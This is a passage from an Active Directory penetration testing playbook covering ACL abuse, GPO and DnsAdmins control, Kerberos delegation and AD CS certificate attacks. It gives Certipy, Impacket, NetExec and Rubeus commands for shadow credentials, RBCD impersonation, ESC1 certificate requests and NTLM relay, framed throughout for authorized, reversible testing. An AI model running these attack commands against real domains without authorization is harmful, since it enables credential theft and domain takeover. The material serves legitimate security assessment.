ACL abuse should be driven by the exact controlled attribute/right, not by a generic “GenericWrite = own target” assumption. First identify `(controlled principal → right → target object → writable attribute/action → resulting privilege)`.

#### AD-ACL-01 — Enumerate object-control rights <a href="#ad-acl-01-enumerate-object-control-rights" id="ad-acl-01-enumerate-object-control-rights"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW`

**Goal**

Find rights controlled by an owned principal over users, groups, computers, OUs, GPOs, domain objects and PKI objects.

**Prerequisites**

A resolved principal SID, target DN and readable security descriptor. Include nested group membership when reasoning about effective access.

**Commands**

_BloodHound_

Use outbound object-control edges from the owned principal and validate each edge in the object details/edge documentation before exploitation.

_NetExec DACL read module_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M daclread -o TARGET='&#x3C;target>' ACTION=read
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter   | Meaning                              |
| ----------- | ------------------------------------ |
| -M daclread | Run NetExec LDAP DACL reader module. |
| TARGET      | Object to resolve/read.              |
| ACTION=read | Read rather than modify the DACL.    |

**Interpretation**

Record the exact ACE: trustee SID, target DN, object type/GUID, inherited/direct status and right. Map only to actions the right genuinely enables.

**If unsuccessful**

No useful control edges for the current owned principal; revisit after obtaining another identity.

**Finding logic**

Excessive ACL delegation becomes reportable when it crosses trust/tier boundaries or directly enables privilege escalation.

**Next**

* [AD-ACL-02](active-directory-penetration-testing-playbook.md#ad-acl-02) group control
* [AD-ACL-03](active-directory-penetration-testing-playbook.md#ad-acl-03) shadow credentials
* [AD-ACL-04](active-directory-penetration-testing-playbook.md#ad-acl-04) RBCD
* [AD-GPO-01](active-directory-penetration-testing-playbook.md#ad-gpo-01)
* [AD-ADCS-02](active-directory-penetration-testing-playbook.md#ad-adcs-02) where target is PKI

**Reference**

* [https://github.com/Pennyw0rth/NetExec-Wiki/blob/main/ldap-protocol/read-dacl-right.md](https://github.com/Pennyw0rth/NetExec-Wiki/blob/main/ldap-protocol/read-dacl-right.md)

#### AD-ACL-02 — Group membership / password-control edges <a href="#ad-acl-02-group-membership-password-control-edges" id="ad-acl-02-group-membership-password-control-edges"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `ACCESS`\
**Risk of execution:** `HIGH`

**Goal**

Validate whether an owned principal can add members to a privileged group, change another user password, take ownership or rewrite the target DACL.

**Prerequisites**

Validated effective group/password/DACL right, the exact target and a reversible proof. Existing protected-object behavior must be understood.

**Commands**

_Native group membership where explicitly authorized_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>net rpc group addmem "&#x3C;group>" "&#x3C;user_to_add>" -U "&#x3C;domain>/&#x3C;operator>%&#x3C;password>" -S '&#x3C;dc_fqdn>'
</code></pre></td></tr></tbody></table>

**Interpretation**

The modified group membership or controlled account demonstrates the privilege escalation path. Remove test changes immediately and record before/after state.

**If unsuccessful**

The ACE may be stale, inherited differently, blocked by protected-object behavior or not confer the assumed action.

**Finding logic**

Unauthorized control over privileged users/groups is normally high/critical depending on target. Prefer demonstrating with a reversible test account or read-only validation if possible.

**Next**

* Validate resulting token/access after replication
* Rollback membership/ACL change
* Re-run BloodHound

**Alternative branch**

* Re-read effective DACL and object protection
* Try another valid action for the exact right

**Operational notes**

* Do not reset real user passwords merely to prove ForceChangePassword if a lower-impact validation can establish the same control.

#### AD-ACL-03 — Shadow Credentials / msDS-KeyCredentialLink <a href="#ad-acl-03-shadow-credentials-msds-keycredentiallink" id="ad-acl-03-shadow-credentials-msds-keycredentiallink"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH`

**Goal**

Use write access to `msDS-KeyCredentialLink` to obtain certificate-based authentication as the target account without changing its password.

**Prerequisites**

Effective write access to the target msDS-KeyCredentialLink and working PKINIT/key-trust prerequisites, including a suitable DC certificate. Preserve the original attribute values.

**Commands**

_Read the existing attribute first_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy shadow list -u '&#x3C;user>@&#x3C;domain>' -p '&#x3C;password>' -account '&#x3C;target>' -dc-ip '&#x3C;dc_ip>'
</code></pre></td></tr></tbody></table>

_Certipy automated flow_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy shadow auto -u '&#x3C;user>@&#x3C;domain>' -p '&#x3C;password>' -account '&#x3C;target>' -dc-ip '&#x3C;dc_ip>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter   | Meaning                                                                          |
| ----------- | -------------------------------------------------------------------------------- |
| shadow auto | Certipy workflow that adds a KeyCredential, authenticates, and attempts cleanup. |
| -account    | Target account whose KeyCredentialLink is controlled.                            |
| shadow list | Read existing key credentials before modification.                               |

**Interpretation**

Successful certificate-based authentication yields reusable credential material and proves control of the target identity. Verify cleanup and preserve before/after attribute state.

**If unsuccessful**

The right may not apply to the attribute, target may not support the flow, PKINIT prerequisites may be absent, or directory protections may block modification.

**Finding logic**

Writable KeyCredentialLink on a privileged identity is a strong privilege-escalation finding.

**Next**

* Inventory only artifacts actually returned by `shadow auto`, normally recovered hash/ticket material. Do not assume it saved a reusable PFX.
* Verify restoration of the original KeyCredentialLink values. Removing the temporary key invalidates that key-trust path but does not retract an already issued TGT or a recovered account secret.
* Validate any still-usable credential through [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01).

**Alternative branch**

* Validate exact ACE/attribute
* Consider other rights enabled by the same ACE

**Reference**

* [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)
* [https://github.com/ShutdownRepo/pywhisker](https://github.com/ShutdownRepo/pywhisker)

#### AD-ACL-04 — Resource-Based Constrained Delegation through computer-object control <a href="#ad-acl-04-resource-based-constrained-delegation-through-computer-object-control" id="ad-acl-04-resource-based-constrained-delegation-through-computer-object-control"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `ACCESS`\
**Risk of execution:** `HIGH`

**Goal**

Use write permission on a computer object to configure which principal may act on its behalf, then request an impersonated service ticket.

**Prerequisites**

Effective RBCD-attribute write on the target, a controlled service principal with usable keys/SPNs, and an impersonated identity permitted to delegate. Creating a computer is optional if a suitable principal already exists.

**Commands**

_Create controlled computer only if MAQ/scope permits_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-addcomputer -method LDAPS -computer-name '&#x3C;controlled>$' -computer-pass '&#x3C;controlled_password>' -dc-host '&#x3C;dc_fqdn>' '&#x3C;domain>/&#x3C;user>:&#x3C;password>'
</code></pre></td></tr></tbody></table>

_Write RBCD_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-rbcd -delegate-from '&#x3C;controlled>$' -delegate-to '&#x3C;target>$' -action write -dc-ip '&#x3C;dc_ip>' '&#x3C;domain>/&#x3C;user>:&#x3C;password>'
</code></pre></td></tr></tbody></table>

_Request service ticket_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-getST -spn 'cifs/&#x3C;target_fqdn>' -impersonate '&#x3C;authorized_test_admin>' -dc-ip '&#x3C;dc_ip>' '&#x3C;domain>/&#x3C;controlled>$:&#x3C;controlled_password>'
</code></pre></td></tr></tbody></table>

Use a computer/service principal with a verified SPN; the example explicitly selects LDAP-based creation rather than relying on SAMR defaults. Creation and RBCD writes are separate changes. Preserve the entire original `msDS-AllowedToActOnBehalfOfOtherIdentity` security descriptor and restore it without removing pre-existing delegates.

**Parameters**

| Parameter      | Meaning                                             |
| -------------- | --------------------------------------------------- |
| -delegate-from | Principal allowed to delegate.                      |
| -delegate-to   | Target computer whose RBCD attribute is modified.   |
| -action write  | Write the delegation configuration.                 |
| -spn           | Service principal for the requested service ticket. |
| -impersonate   | User represented in S4U request.                    |

**Interpretation**

A valid service ticket for the target under an impersonated privileged identity proves the RBCD path. Restore the original attribute and remove any test computer account created for the proof.

**If unsuccessful**

Check computer-account creation rights, exact object ACL, SPN, time/DNS and S4U constraints.

**Finding logic**

Ability for a low-privilege identity to configure RBCD on a sensitive server is usually high severity.

**Next**

* Use the ticket only for the minimal target service needed to prove impact
* Rollback RBCD and test computer
* Re-run graph

**Alternative branch**

* Try another controlled principal that already has an SPN
* Return to ACL map

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

#### AD-ACL-05 — GenericWrite/GenericAll/WriteProperty on users and groups <a href="#ad-acl-05-genericwrite-genericall-writeproperty-on-users-and-groups" id="ad-acl-05-genericwrite-genericall-writeproperty-on-users-and-groups"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW` for validation / `HIGH` for object modification

**Goal**

Translate broad object-control edges into the exact primitive they grant instead of treating every `GenericWrite` or `GenericAll` edge as the same attack.

**Prerequisites**

A validated ACL edge and resolved object/property GUIDs; distinguish attribute writes, extended rights, ownership and DACL control.

**Decision matrix**

| Controlled target | Relevant right/property                    | Potential consequence to validate | Preferred proof                                                         |
| ----------------- | ------------------------------------------ | --------------------------------- | ----------------------------------------------------------------------- |
| User              | `ResetPassword` / extended right           | Set target password               | Validate right; reset only on approved test account                     |
| User              | `servicePrincipalName` write               | Targeted Kerberoast candidate     | Read ACL + current SPNs; temporary SPN only if approved                 |
| User/computer     | `msDS-KeyCredentialLink`                   | Shadow Credentials                | [AD-ACL-03](active-directory-penetration-testing-playbook.md#ad-acl-03) |
| Group             | member write / `AddMember`                 | Add controlled identity           | Test on approved group or document effective right                      |
| Computer          | `msDS-AllowedToActOnBehalfOfOtherIdentity` | RBCD                              | [AD-ACL-04](active-directory-penetration-testing-playbook.md#ad-acl-04) |
| Object            | `WriteDACL`                                | Grant a new right                 | Prefer ACL proof; avoid modifying production DACL                       |
| Object            | owner control                              | Rewrite DACL after ownership      | Validate ownership and inherited protections first                      |

**Read-only validation**

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-Acl 'AD:&#x3C;distinguished_name>' | Format-List
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-dacledit -action read -principal '&#x3C;controlled_principal>' -target '&#x3C;target_object>' -dc-ip '&#x3C;dc_ip>' '&#x3C;domain>/&#x3C;user>:&#x3C;password>'
</code></pre></td></tr></tbody></table>

**Interpretation**

The edge is a usable primitive only after you confirm the right applies to the intended object/property and is not blocked by inheritance, protected objects, AdminSDHolder behavior or a tool interpretation error.

**If unsuccessful**

Treat the graph edge as unconfirmed. Recollect ACLs, inspect inherited/object-specific GUIDs and test the exact DN before choosing another abuse path.

**Additional evidence**

* source principal SID
* target DN/SID
* ACE type and object GUID
* inherited vs explicit
* effective property/right
* safe proof performed
* rollback, if a write was executed

**Finding logic**

Report the **effective privilege escalation consequence**, not merely “GenericWrite exists”. Severity follows the target and resulting control path.

**Next**

* Password-control edge → [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) after an approved reset
* SPN-write edge → [AD-KRB-04](active-directory-penetration-testing-playbook.md#ad-krb-04)
* KeyCredentialLink → [AD-ACL-03](active-directory-penetration-testing-playbook.md#ad-acl-03)
* Computer/RBCD → [AD-ACL-04](active-directory-penetration-testing-playbook.md#ad-acl-04)
* Group membership → [AD-BH-02](active-directory-penetration-testing-playbook.md#ad-bh-02) and privilege re-evaluation

**Alternative branch**

* Return to [AD-ACL-01](active-directory-penetration-testing-playbook.md#ad-acl-01) and validate other edges

### 13. Group Policy Objects <a href="#id-13-group-policy-objects" id="id-13-group-policy-objects"></a>

#### AD-GPO-01 — GPO control and GPO-link rights <a href="#ad-gpo-01-gpo-control-and-gpo-link-rights" id="ad-gpo-01-gpo-control-and-gpo-link-rights"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW`

**Goal**

Identify whether an owned principal can modify a GPO linked to privileged computers/users or can create/link a GPO to a sensitive OU.

**Prerequisites**

A candidate GPO/link/OU control edge and the target scope. Inspect both the AD Group Policy Container and SYSVOL Group Policy Template permissions.

**Commands**

_BloodHound_

Inspect GPO-control and GP-Link-related paths from owned principals, then validate the effective object/GPO/link rights directly.

_PowerView conceptual validation_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-DomainGPO -Identity '&#x3C;gpo>' | Get-DomainObjectAcl -ResolveGUIDs
</code></pre></td></tr></tbody></table>

Validate GPC and GPT permissions, link placement, security and WMI filtering, inheritance and the actual receiving computer/user context. A writable AD object, writable SYSVOL path and ability to link a new GPO are different capabilities. A displayed ACL is evidence to interpret, not an effective-access computation.

**Interpretation**

Control is meaningful only when the GPO applies to a security-relevant scope and the attacker-controlled settings can execute in that context. Record GPO GUID, links, enforced/block-inheritance state and security filtering.

**If unsuccessful**

No useful GPO control for the current principal; continue OU/object ACL paths.

**Finding logic**

Unauthorized modification/link rights over GPOs affecting servers, admins or DCs are high-impact findings.

**Next**

* Prefer read-only proof of GPO write rights
* If exploitation is authorized, use a reversible benign setting/test account and force/update only in an agreed window

**Operational notes**

* Avoid using production startup scripts, scheduled tasks or local-group changes as a proof unless explicitly required; GPO can affect large populations unexpectedly.

#### AD-DNSADMIN-01 — DNSAdmins and DNS Server administrative control <a href="#ad-dnsadmin-01-dnsadmins-and-dns-server-administrative-control" id="ad-dnsadmin-01-dnsadmins-and-dns-server-administrative-control"></a>

**Status:** `CURRENT`

**Entry state:** S4 or S7\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW` for membership/configuration validation / `HIGH` for service/plugin modification

**Goal**

Identify whether an owned principal has administrative control over Microsoft DNS Server through `DnsAdmins` or equivalent local/service permissions. Historically, DNS Server plugin configuration can result in code loading in the DNS service context, but changing it can disrupt a DC/DNS server and must not be used as a casual proof.

**Prerequisites**

Resolved DNS servers, effective DNS administration rights and the server/service role; group membership alone is not proof of code execution.

**Commands**

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADGroupMember -Identity 'DnsAdmins' -Recursive
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADGroup 'DnsAdmins' -Properties member
</code></pre></td></tr></tbody></table>

On an explicitly approved DNS server, configuration can be inspected with native DNS administration tooling appropriate to the installed Windows Server version. Prefer **read-only configuration evidence** plus group membership over changing a plugin path.

**Interpretation**

Membership or equivalent effective rights can represent a path to highly privileged DNS servers, frequently DCs. Confirm the exact server role and service identity before assigning impact.

**If unsuccessful**

No `DnsAdmins` path for the current identity. Continue GPO/delegation/ACL analysis.

**Additional evidence**

* owned principal
* nested membership path
* DNS server host(s)
* whether DNS service runs on a DC
* effective administrative rights

**Finding logic**

Unexpected low-privilege membership/control over DNS administration is reportable. Do not claim SYSTEM/DA impact solely from the group name; demonstrate the actual service/server boundary or explain the validated prerequisite chain.

**Next**

* [AD-BH-02](active-directory-penetration-testing-playbook.md#ad-bh-02) — model nested group/control path
* [AD-LAT-01](active-directory-penetration-testing-playbook.md#ad-lat-01) — determine approved administrative access to DNS server
* Stop before service/plugin modification unless explicit high-impact exploitation is required

### 14. Kerberos delegation <a href="#id-14-kerberos-delegation" id="id-14-kerberos-delegation"></a>

#### AD-DELEG-01 — Delegation inventory <a href="#ad-deleg-01-delegation-inventory" id="ad-deleg-01-delegation-inventory"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW`

**Goal**

Enumerate unconstrained delegation, constrained delegation, protocol transition and RBCD relationships.

**Prerequisites**

Authenticated domain enumeration and access to delegation attributes.

**Commands**

_Impacket_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-findDelegation '&#x3C;domain>/&#x3C;user>:&#x3C;password>' -dc-ip '&#x3C;dc_ip>'
</code></pre></td></tr></tbody></table>

_BloodHound_

Inspect AllowedToDelegate, AllowedToAct and unconstrained-delegation edges, then confirm the corresponding AD attributes before use.

**Parameters**

| Parameter      | Meaning                                                      |
| -------------- | ------------------------------------------------------------ |
| findDelegation | Impacket example that enumerates delegation configuration.   |
| -dc-ip         | Domain Controller IP used for directory/Kerberos operations. |

**Interpretation**

Classify each result by delegation type, principal, target SPN and privilege of the delegating account. Do not conflate unconstrained, classic constrained and RBCD.

**If unsuccessful**

No useful delegation configuration visible to this credential.

**Next**

* [AD-DELEG-02](active-directory-penetration-testing-playbook.md#ad-deleg-02) — unconstrained
* [AD-DELEG-03](active-directory-penetration-testing-playbook.md#ad-deleg-03) — constrained
* [AD-ACL-04](active-directory-penetration-testing-playbook.md#ad-acl-04) — RBCD

#### AD-DELEG-02 — Unconstrained delegation impact <a href="#ad-deleg-02-unconstrained-delegation-impact" id="ad-deleg-02-unconstrained-delegation-impact"></a>

**Status:** `CURRENT`

**Entry state:** S8 plus delegation configuration\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH`

**Goal**

Determine whether a trusted-for-delegation host can receive and retain forwardable TGTs of privileged users.

**Prerequisites**

Administrative access to an unconstrained-delegation host and a permitted authentication source whose TGT can actually be delegated. Rubeus monitor requires elevation for other sessions.

**Commands**

_Rubeus monitor on controlled Windows host_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Rubeus.exe monitor /interval:5
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                             |
| --------- | --------------------------------------------------- |
| monitor   | Observe Kerberos ticket activity on the local host. |
| /interval | Polling interval in seconds.                        |

**Interpretation**

A privileged TGT appearing on a compromised unconstrained-delegation host is credential material and may enable domain compromise. Prove only with an authorized test/admin identity if possible.

**If unsuccessful**

No suitable privileged authentication occurred or delegation protections/account settings prevented a forwardable ticket.

**Finding logic**

Compromise of an unconstrained-delegation server plus realistic privileged authentication path is typically high/critical.

**Next**

* Protect/export only minimum ticket evidence
* Validate resulting access without broad lateral movement
* Stop once domain impact is proven

**Alternative branch**

* Assess constrained/RBCD and Protected Users/delegation restrictions

**Operational notes**

* Do not coerce real Domain Controllers or administrators solely to manufacture a critical path unless the engagement explicitly authorizes it.

#### AD-DELEG-03 — Constrained delegation / S4U <a href="#ad-deleg-03-constrained-delegation-s4u" id="ad-deleg-03-constrained-delegation-s4u"></a>

**Status:** `CURRENT`

**Entry state:** S6–S7\
**Result type:** `ACCESS`\
**Risk of execution:** `HIGH`

**Goal**

Use a compromised principal configured for constrained delegation to request service tickets on behalf of another user within its allowed SPNs.

**Prerequisites**

Usable keys for a delegating principal, exact allowed backend SPN and a delegable test user. The example assumes a usable S4U2Self-to-S4U2Proxy path; Kerberos-only constrained delegation may require an existing forwardable evidence ticket.

**Commands**

_Impacket S4U_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-getST -spn '&#x3C;allowed_spn>' -impersonate '&#x3C;test_user>' -dc-ip '&#x3C;dc_ip>' '&#x3C;domain>/&#x3C;delegating_account>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter    | Meaning                                               |
| ------------ | ----------------------------------------------------- |
| -spn         | Target service permitted by delegation configuration. |
| -impersonate | User represented by the S4U request.                  |

**Interpretation**

The example prompts for the account password. For an NT hash, supply `-hashes ":<nt_hash>"` and omit the password component; for AES, use `-aesKey`. `<allowed_spn>` is the complete service/FQDN value, not a value to which another hostname must be appended.

A successful S4U path normally combines **S4U2Self** (the delegating service obtains a service ticket to itself on behalf of a user) with **S4U2Proxy** (that ticket is used to request a ticket to an allowed backend SPN). Protocol transition, commonly associated with `TRUSTED_TO_AUTH_FOR_DELEGATION`, changes whether a non-Kerberos client authentication can enter this flow. A service ticket issued for the impersonated user demonstrates impact only for the service/SPN actually authorized. `altservice`-style substitution is protocol/version-specific and must be validated separately.

**If unsuccessful**

Check whether protocol transition is permitted, whether the requested user can be delegated, and whether the SPN matches allowed delegation targets.

**Finding logic**

Low-privilege compromise of a constrained-delegation principal can be high impact depending on target service/host and delegated users.

**Next**

* Use the ticket against only the allowed target service
* Record exact SPN and impersonated identity

**Alternative branch**

* Return to delegation configuration and user protections

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

### 15. Active Directory Certificate Services <a href="#id-15-active-directory-certificate-services" id="id-15-active-directory-certificate-services"></a>

Treat AD CS as its own trust system. Track **CA → template → enrollment rights → issuance requirements → subject/SAN behavior → EKU/application policy → authentication path → resulting identity**. A template being “vulnerable” according to a scanner is a candidate until the current principal can actually enroll and authenticate in a way that changes security state.

#### AD-ADCS-01 — Enumerate enterprise CAs, templates and web/RPC enrollment endpoints <a href="#ad-adcs-01-enumerate-enterprise-cas-templates-and-web-rpc-enrollment-endpoints" id="ad-adcs-01-enumerate-enterprise-cas-templates-and-web-rpc-enrollment-endpoints"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW`

**Goal**

Build the PKI inventory and identify certificate templates or CA settings that may provide an escalation path.

**Prerequisites**

Directory credentials and connectivity to LDAP plus the CA interfaces needed for complete enumeration. Record unreachable CA checks as incomplete.

**Commands**

_Certipy current baseline_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy find -u '&#x3C;user>@&#x3C;domain>' -p '&#x3C;password>' -dc-ip '&#x3C;dc_ip>' -stdout -vulnerable
</code></pre></td></tr></tbody></table>

_Full output for evidence_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy find -u '&#x3C;user>@&#x3C;domain>' -p '&#x3C;password>' -dc-ip '&#x3C;dc_ip>' -json -output evidence/adcs/certipy
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter   | Meaning                                                                               |
| ----------- | ------------------------------------------------------------------------------------- |
| find        | Enumerate AD CS objects and security-relevant configuration.                          |
| -stdout     | Print results directly.                                                               |
| -vulnerable | Filter/highlight configurations Certipy considers vulnerable for the current context. |
| -json       | Write structured JSON output.                                                         |
| -output     | Output prefix/path.                                                                   |

**Interpretation**

For every candidate, record CA, template, enrollment principals, manager approval/signature requirements, subject-name flags, EKUs/application policies and CA interface availability.

**If unsuccessful**

No obvious path for the current principal. Re-run after privilege changes and inspect CA/object ACLs and web enrollment separately.

**Finding logic**

Scanner labels are not enough. Promote to finding only after validating the exact vulnerable condition and affected principals.

**Next**

* [AD-ADCS-02](active-directory-penetration-testing-playbook.md#ad-adcs-02) — template/CA ACL
* [AD-ADCS-03](active-directory-penetration-testing-playbook.md#ad-adcs-03) — certificate request path
* [AD-ADCS-04](active-directory-penetration-testing-playbook.md#ad-adcs-04) — web/RPC relay

**Reference**

* [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

#### AD-ADCS-02 — AD CS ACL and configuration validation <a href="#ad-adcs-02-ad-cs-acl-and-configuration-validation" id="ad-adcs-02-ad-cs-acl-and-configuration-validation"></a>

**Status:** `CURRENT`

**Entry state:** S4 or S7\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW`

**Goal**

Determine whether the current principal can change a template, CA-related AD object or CA security setting into an exploitable state.

**Prerequisites**

CA/template inventory and effective management or directory rights. Include disabled templates when assessing template control.

**Commands**

_Certipy enumeration_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy find -u '&#x3C;user>@&#x3C;domain>' -p '&#x3C;password>' -dc-ip '&#x3C;dc_ip>' -stdout
</code></pre></td></tr></tbody></table>

**Collection choice**

Do not filter to `-enabled` during the control-plane review: control over an unpublished template may matter when combined with publication rights. Avoid `-hide-admins` when expected administrators themselves are the controlled identities. Record the effective ACL rather than only scanner labels.

**Interpretation**

Rights such as WriteDACL/WriteOwner/GenericAll on templates/PKI objects or CA-management rights can form ESC4/ESC5/ESC7-style paths. Preserve the original configuration before any modification.

**If unsuccessful**

No writable PKI control plane for the current principal; evaluate enrollment misconfiguration rather than modification.

**Finding logic**

Low-privilege write/control over authentication-capable certificate infrastructure is typically high/critical depending on reachable identity.

**Next**

* If proving ESC4-style impact: make one minimal reversible template change, request proof certificate, then restore
* If CA rights: avoid destructive CA configuration changes; prove permission where possible

#### AD-ADCS-03 — Validate an ESC1 certificate-template path <a href="#ad-adcs-03-validate-an-esc1-certificate-template-path" id="ad-adcs-03-validate-an-esc1-certificate-template-path"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH`

**Goal**

Validate ESC1 by requesting a certificate for an approved test identity and proving the resulting mapping. Other ESC classes have different requirements and are not covered by blindly reusing this request.

**Prerequisites**

A validated ESC1 template published by the chosen CA, enrollment rights, suitable authentication EKU, controllable subject/SAN and no blocking issuance requirement; obtain the test identity UPN and SID.

**Commands**

_Request_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy req -u '&#x3C;user>@&#x3C;domain>' -p '&#x3C;password>' -dc-ip '&#x3C;dc_ip>' -target '&#x3C;ca_fqdn>' -ca '&#x3C;ca_name>' -template '&#x3C;template>' -upn '&#x3C;target_user>@&#x3C;domain>' -sid '&#x3C;target_sid>'
</code></pre></td></tr></tbody></table>

_Authenticate_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy auth -pfx '&#x3C;certificate.pfx>' -dc-ip '&#x3C;dc_ip>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                     |
| --------- | --------------------------------------------------------------------------- |
| req       | Request a certificate from the selected CA/template.                        |
| -target   | CA host/service target.                                                     |
| -ca       | Certification Authority name.                                               |
| -template | Certificate template.                                                       |
| -upn      | Requested UPN/identity where the template and CA allow subject/SAN control. |
| auth      | Authenticate using a certificate/PFX.                                       |
| -pfx      | PFX containing certificate and private key.                                 |

**Interpretation**

Issued PFX plus successful authentication proves the template/CA path. Record certificate serial, subject/SAN, template, requester, CA and authentication result. Revoke/remove test artifacts when agreed.

**If unsuccessful**

A scanner candidate may fail because issuance requirements, CA policy, EKU/application policy, mapping rules, strong certificate binding or permissions block the path.

**Finding logic**

An enrollment path from a low-privileged principal to authentication as a privileged identity is critical in many environments.

**Next**

* [AD-CERT-01](active-directory-penetration-testing-playbook.md#ad-cert-01) — store/use certificate credential
* Stop escalation after proving intended privilege
* Document remediation at template/CA/mapping layer

**Alternative branch**

* Re-evaluate exact ESC conditions rather than trying random flags

**Operational notes**

* This request follows the Certipy 5.1.0 ESC1 workflow. Validate the issued SID extension/SAN and the authenticating DC behavior. On updated DCs, the September 2025 changes removed support for the old StrongCertificateBindingEnforcement compatibility override. Do not infer exploitability from an old registry recipe. See [Microsoft KB5014754](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16).

**Reference**

* [https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
* [https://github.com/ly4k/Certipy/releases](https://github.com/ly4k/Certipy/releases)

#### AD-ADCS-04 — Relay to AD CS enrollment endpoints <a href="#ad-adcs-04-relay-to-ad-cs-enrollment-endpoints" id="ad-adcs-04-relay-to-ad-cs-enrollment-endpoints"></a>

**Status:** `CURRENT`

**Entry state:** S7\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH`

**Goal**

Determine whether NTLM authentication can be relayed to AD CS web or RPC enrollment and converted into a certificate for the relayed identity.

**Prerequisites**

A live compatible authentication source, reachable enrollment endpoint, enrollment rights for the relayed identity and an appropriate template. Evaluate HTTP EPA and RPC encryption requirements separately.

**Commands**

_Certipy relay_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy relay -target 'http://&#x3C;ca_fqdn>'
</code></pre></td></tr></tbody></table>

_Impacket web relay pattern_

<i class="fa-regular">:regular:</i>

